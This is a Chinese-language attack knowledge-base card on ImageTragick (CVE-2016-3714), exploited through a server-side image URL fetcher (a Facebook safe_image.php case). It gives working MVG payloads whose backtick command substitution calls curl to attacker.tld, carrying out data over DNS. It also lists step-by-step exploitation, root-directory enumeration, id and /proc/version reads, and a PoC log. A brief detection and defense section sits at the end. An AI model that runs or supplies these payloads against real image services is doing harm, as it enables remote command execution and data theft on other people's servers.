---
id: web-generic-imagemagick-imagetragick-image-url-fetch-blind-dns
title: 服务端图片 URL 抓取转码触发 ImageTragick（CVE-2016-3714）：MVG image over 反引号命令注入 + DNS 外带盲执行
type: scenario
domain: web
path: web/generic/file-upload
technique: imagemagick-imagetragick-image-url-fetch-backtick-dns-exfil
tags:
- web
- imagemagick
- imagetragick
- cve-2016-3714
- command-injection
- mvg
- image-proxy
- dns-exfil
- blind-rce
cve:
- CVE-2016-3714
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1415
  verified_at: '2026-12-20T08:59:04+08:00'
  notes: 按原文核对：picture 参数→CDN safe_image.php?url= 服务端抓取（facebookexternalhit/1.1/31.13.97.*）→MVG image over 反引号载荷→DNS 外带（whois LLA1-11）→ls / 枚举、id=uid=99(nobody)、/proc/version base64/base32 外带，步骤与 PoC 与原文一致；三张图已核对。CVE-2016-3714 为原文所述 ImageTragick 漏洞；原文未给版本号，未设 affected_versions。与同 CVE 的 PHP Imagick 本地 MVG 卡相比入口/PoC/环境不同，并列保留。
url: /docs/web/generic/file-upload/web-generic-imagemagick-imagetragick-image-url-fetch-blind-dns/
draft: false
kb_aliases:
- ImageTragick 远程图片利用
- 外链图片转码 RCE
- MVG image over 反引号
- safe_image.php 命令注入
- picture 参数 ImageMagick
- 图片抓取服务命令注入
- CVE-2016-3714 盲打
---

## 一句话结论

当服务端有“按用户提供的 URL 抓取外部图片并用 ImageMagick 转码/生成缩略图（图片代理、分享预览的 `picture` 参数 → CDN `safe_image.php?...&url=`）”的链路时，可把 URL 指向 MVG 载荷：`push graphic-context / viewbox 0 0 640 480 / image over 0,0 0,0 'https://127.0.0.1/x.php?x=%60curl "http://<data>.attacker.tld/" -d @- > /dev/null%60' / pop graphic-context`——ImageMagick 处理 https URL 时经 delegate 把 URL 交给 shell，反引号被当作命令替换执行，无需上传文件即可在抓取服务器上以 Web 进程身份执行命令；无回显时把命令输出拼进子域名发 DNS 查询外带（如遍历 `ls /` 的结果出现在权威 DNS 日志），原文据此从 Facebook 服务器收到 DNS 查询证明了命令执行（执行身份 uid=99(nobody)）。

## 原理

- **ImageTragick（CVE-2016-3714）**：ImageMagick 通过 delegate（curl/wget 等外部命令）抓取 http/https URL 时，未对 URL 中的 shell 元字符（反引号 `` ` ``、`|`、引号等）做过滤，URL 被拼进 shell 命令行，`image over` 的 URL 中反引号包裹的内容会被 shell 先执行（`x=%60curl ...%60` URL 解码后即 `` `curl ...` ``）。
- **交付面是服务端图片抓取而非上传**：大型站点常让服务端代替用户抓取外链图片（分享/预览对话框的 `picture` 参数、头像 URL、图片代理）。页面源码可见图片被重写为 CDN 的 `safe_image.php?d=...&w=158&h=158&url=https%3A%2F%2F...`，说明服务端会下载该 URL 并转码生成缩略图——抓取到的内容交给 ImageMagick 解析即触发。
- **盲执行与外带**：转码在服务端进行，命令输出不回显。用 `curl "http://$x.attacker.tld/"` 把变量拼进子域名，让每条输出变成一次 DNS 查询落入攻击者控制的权威 DNS 日志（whois 可查查询来源 IP 为自己/目标，原文为 Facebook 网段 `31.13.*.*`，netname LLA1-11）；`curl ... -d @-` 还可把 stdin 作为 POST 数据，但 DNS 场景下子域名本身即数据通道。
- **原文验证过程**：先确认服务端抓取（`nc -lvvv` 收到 `facebookexternalhit/1.1` 来自 `31.13.97.*` 的请求）；再用反引号载荷；最初只监听 HTTP 未看到请求，改用 DNS 外带后看到 `record_under_attacker_controled_ns_server.attacker.tld` 的 A 查询来自 Facebook IP。随后 `for i in $(ls /) ; do curl "http://$i.attacker.tld/" ...` 在 DNS 日志中列出 home/boot/dev/bin 等目录；`id` 输出 `uid=99(nobody)`、`groups=99(nobody)`；`cat /proc/version | base64`（或 base32）经 DNS 外带提交给厂商。

## 触发条件

- 服务端存在“用户可控图片 URL → 服务端下载 → ImageMagick/GraphicsMagick 解析转码（缩略图、缓存、格式转换）”的链路（分享预览、头像、图片代理、CDN 图片安全缓存）。
- 目标 ImageMagick 为受 CVE-2016-3714 影响版本且未禁用 https/http delegate、未用 policy.xml 限制 MVG/MSL 等 coder（或按内容魔数识别 MVG）。
- 攻击者无需上传文件，只要能控制传入的图片 URL；有可控域名与 DNS 日志用于盲外带；目标服务器出站 DNS/HTTP 可达。
- 原文未给出受影响版本号（漏洞于 2016 年披露）。

## 利用步骤

1. 找图片抓取入口：观察分享/预览/评论等功能的图片参数（如 `picture=`、`url=`、`avatar=`）；页面里图片被改写为 `safe_image.php?...&url=<原URL>&w=158&h=158` 即说明服务端会抓取并转码。
2. 用 `nc -lvvv 8088` 起监听，把图片 URL 指向自己，确认服务端来抓（原文看到 `facebookexternalhit/1.1`、源 IP `31.13.97.*`）。
3. 构造 MVG 载荷（反引号内放命令），把 URL 中的反引号写成 `%60`（或直接托管为图片 URL），作为图片参数提交：
   ```text
   push graphic-context
   viewbox 0 0 640 480
   image over 0,0 0,0 'https://127.0.0.1/x.php?x=%60curl "http://record.attacker.tld/" -d @- > /dev/null%60'
   pop graphic-context
   ```
4. 看 DNS 日志确认来源 IP 与查询；把命令换成枚举与读取：
   ```text
   push graphic-context
   viewbox 0 0 640 480
   image over 0,0 0,0 'https://127.0.0.1/x.php?x=%60for i in $(ls /) ; do curl "http://$i.attacker.tld/" -d @- > /dev/null; done%60'
   pop graphic-context
   ```
   DNS 日志出现 `home.attacker.tld`、`boot.attacker.tld`、`bin.attacker.tld` 等。
5. 读执行身份：`id` 输出拼子域名（`uid=99(nobody).attacker.tld`、`groups=99(nobody).attacker.tld`）；`cat /proc/version | base64` 经 DNS 外带（或 base32 DNS 隧道）。

## PoC

```text
# 1) 服务端抓取确认
nc -lvvv 8088
# Connection from 31.13.97.* port 8088 accepted
# GET /exploit.png?ddfadsvdbv HTTP/1.1
# User-Agent: facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)

# 2) MVG 载荷（反引号命令替换）
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'https://127.0.0.1/x.php?x=%60curl "http://record.attacker.tld/" -d @- > /dev/null%60'
pop graphic-context

# 3) DNS 外带枚举根目录
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'https://127.0.0.1/x.php?x=%60for i in $(ls /) ; do curl "http://$i.attacker.tld/" -d @- > /dev/null; done%60'
pop graphic-context

# 4) DNS 日志/查询回显（示意）
# NAME: record_under_attacker_controled_ns_server.attacker.tld, Type: A  <- 来自 31.13.*.* (Facebook)
# NAME: home.attacker.tld / boot.attacker.tld / bin.attacker.tld ...
# NAME: uid=99(nobody).attacker.tld, Type: 28
# NAME: groups=99(nobody).attacker.tld, Type: A
```

## 变体与关联

- 同 CVE 的 PHP Imagick/上传入口（`fill 'url(https://...\"|cmd\")'`，webshell 绕过 disable_functions）见 [[web-php-rce-imagemagick-cve-2016-3714-mvg-command-injection]]；MVG `image Over '|cmd'` 管道与 Ghostscript `%pipe%` 见 [[web-generic-file-upload-ghostscript-ps-pipe-command-execution]]。
- 服务端图片 URL 抓取类入口与 SSRF 面见 [[web-generic-ssrf-feedback-image-url-fetch]]、[[web-generic-ssrf-avatar-urlopen-internal-service]]、[[web-generic-file-upload-jquery-file-upload-uploadhandler-imagick-pingimage-rce]]（ImageMagick 解析攻击者内容的其他入口）。
- DNS 外带通用手法见 [[web-generic-command-injection-blind-exfil-dns-numbered-chunks]]；也可用 `cat /proc/version | base64` / base32 DNS 隧道（SANS DNS tunneling 文档）。
- 边界：ImageMagick 修复后（delegate 参数转义/默认 policy 禁 MVG/HTTPS/HTTP）或 CDN 只缓存不转码、未把远端内容交 ImageMagick 解析时不成立；出站 DNS 被禁则外带失败（可换 HTTP 回连）。

## 检测与防御

- 升级 ImageMagick，启用严格 policy.xml（禁用 MVG/MSL/EPHEMERAL 等 coder 及 https/http delegate），转码只接受重编码后的位图。
- 图片抓取/代理/转码服务不要把用户提供的远端内容直接交给 ImageMagick 解析；对抓取内容做格式白名单与重新编码，限制出站访问。
- 检测：`safe_image.php` 等抓取接口的 URL 参数中出现 `%60`/反引号/`|`/`push graphic-context`/`image over`；转码服务器出现异常子域名 DNS 查询（长串、目录名、uid= 等）；ImageMagick delegate 子进程由 Web 进程拉起 curl/wget/sh。
